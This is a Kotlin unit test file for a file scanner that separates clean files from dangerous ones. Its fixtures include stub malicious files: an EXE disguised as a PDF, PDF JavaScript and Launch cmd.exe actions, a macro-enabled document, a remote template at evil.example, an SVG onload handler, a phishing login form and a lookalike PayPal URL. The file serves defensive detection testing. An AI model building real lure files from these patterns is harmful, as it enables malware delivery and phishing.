package app.vigil.security.files

import org.junit.Assert.*
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class FileScannerTest {
    @Test fun fileReputationSeparatesOutageHintAndConfirmedListing() {
        fun parse(body: String) = FileIntel.parse(kotlinx.serialization.json.Json.parseToJsonElement(body) as kotlinx.serialization.json.JsonObject)
        for (body in listOf("{}", """{"malware":false}""", """{"malware":null,"configured":false}"""))
            assertFalse(parse(body).answered)
        val cached = parse("""{"malware":null}""")
        assertTrue(cached.answered)
        assertNull(cached.malware)
        val weak = parse("""{"malware":null,"hint":"Under review","configured":true}""")
        assertEquals("Under review", weak.hint)
        assertNull(weak.malware)
        assertEquals("Listed sample", parse("""{"malware":"Listed sample"}""").malware)
    }
    private fun zip(vararg files: Pair<String, String>): ByteArray { val bo = ByteArrayOutputStream(); ZipOutputStream(bo).use { z -> files.forEach { (n, c) -> z.putNextEntry(ZipEntry(n)); z.write(c.toByteArray()); z.closeEntry() } }; return bo.toByteArray() }
    private fun v(name: String, b: ByteArray) = FileScanner.scanBytes(null, name, b)

    @Test fun cleanFilesStayClean() {
        assertEquals(FileScanner.Level.CLEAN, v("report.pdf", "%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF".toByteArray()).level)
        assertEquals(FileScanner.Level.CLEAN, v("letter.docx", zip("[Content_Types].xml" to "<Types/>", "word/document.xml" to "<w:document>Hello team</w:document>")).level)
        val png = byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 13, 10, 26, 10) + ByteArray(100) + "IEND".toByteArray() + ByteArray(4)
        assertEquals(FileScanner.Level.CLEAN, v("photo.png", png).level)
    }
    @Test fun dangerousFilesAreCaught() {
        assertEquals(FileScanner.Level.DANGEROUS, v("invoice.pdf", "MZ\u0090\u0000 program".toByteArray()).level)                 // EXE disguised as PDF
        assertEquals(FileScanner.Level.DANGEROUS, v("invoice.pdf.exe", "MZ\u0090\u0000".toByteArray()).level)                     // double extension
        assertEquals(FileScanner.Level.DANGEROUS, v("doc.pdf", "%PDF-1.4\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("doc.pdf", "%PDF-1.4\n<< /S /Launch /F (cmd.exe) >>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("pay.docm", zip("word/document.xml" to "<x/>", "word/vbaProject.bin" to "x")).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("cv.docx", zip("word/document.xml" to "<x/>", "word/_rels/settings.xml.rels" to "<Relationship Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://evil.example/t.dotm\" TargetMode=\"External\"/>")).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("photos.zip", zip("IMG_001.jpg.exe" to "MZ")).level)
        val jpgWithExe = byteArrayOf(0xFF.toByte(), 0xD8.toByte(), 0xFF.toByte()) + ByteArray(200) + byteArrayOf(0xFF.toByte(), 0xD9.toByte()) + "MZ".toByteArray() + ByteArray(2000)
        assertEquals(FileScanner.Level.DANGEROUS, v("cat.jpg", jpgWithExe).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("logo.svg", "<svg xmlns='x' onload='fetch(1)'></svg>".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("login.html", "<html><form action=\"https://x.example/p\"><input type=\"password\"></form></html>".toByteArray()).level)
    }
    @Test fun obfuscatedPdfNamesDecoded() {
        assertEquals(FileScanner.Level.DANGEROUS, v("a.pdf", "%PDF-1.4\n<< /Open#41ction << /S /J#61vaScript /J#53 (x) >> >>".toByteArray()).level)
    }

    @Test fun compressedBytesAndEncodedMimeNamesAreNotScripts() {
        val tokens = "/OpenAction 7 0 R /JS\u0006 /JS-long /application#2Fmsword " + "#20".repeat(16)
        val pdf = "%PDF-1.7\n<< $tokens >>"
        assertEquals(FileScanner.Level.CLEAN, v("paper.pdf", pdf.toByteArray()).level)
        assertEquals(FileScanner.Level.SUSPICIOUS,
            v("paper.pdf", "$pdf /Type/EmbeddedFile".toByteArray()).level)
        assertEquals(FileScanner.Level.DANGEROUS, v("paper.pdf", "$pdf /JS(x)".toByteArray()).level)
    }

    @Test fun externalOfficeTargetsDoNotBorrowAnotherRelationshipsType() {
        val template = """<Relationship Type="relationships/attachedTemplate" Target="local.dotx"/>"""
        val link = """<Relationship TargetMode="External" Type="relationships/hyperlink" Target="https://www.google.com/"/>"""
        fun doc(rel: String) = v("a.docx", zip("word/document.xml" to "<x/>",
            "word/_rels/document.xml.rels" to "<Relationships>$rel</Relationships>"))
        assertEquals(FileScanner.Level.CLEAN, doc(template + link).level)
        val remote = doc("""<r:Relationship TargetMode='External' Target='https://example.org/test?token=private' Type='relationships/attachedTemplate'/>""")
        assertEquals(FileScanner.Level.DANGEROUS, remote.level)
        assertTrue(remote.findings.none { "private" in it.text || "example.org" in it.text })
    }

    @Test fun pdfAndOfficeLinksUseTheSameLocalCheckWithoutExposingThePath() {
        val url = "https://paypal.com.example.org/private"
        val hex = url.toByteArray().joinToString("") { "%02x".format(it) }
        val pdf = "%PDF-1.7\n<< /S/URI /URI "
        val docs = listOf(
            v("a.pdf", "$pdf($url) >>".toByteArray()),
            v("b.pdf", "$pdf<$hex> >>".toByteArray()),
            v("a.xlsx", zip("xl/_rels/workbook.xml.rels" to
                """<Relationship Type="relationships/hyperlink" Target="$url" TargetMode="External"/>"""))
        )
        for (doc in docs) {
            assertEquals(doc.type, FileScanner.Level.DANGEROUS, doc.level)
            assertTrue(doc.findings.none { "private" in it.text })
        }
        val partial = v("c.pdf", "$pdf(https://example.org/".toByteArray())
        assertTrue(partial.weakReport)
    }
}
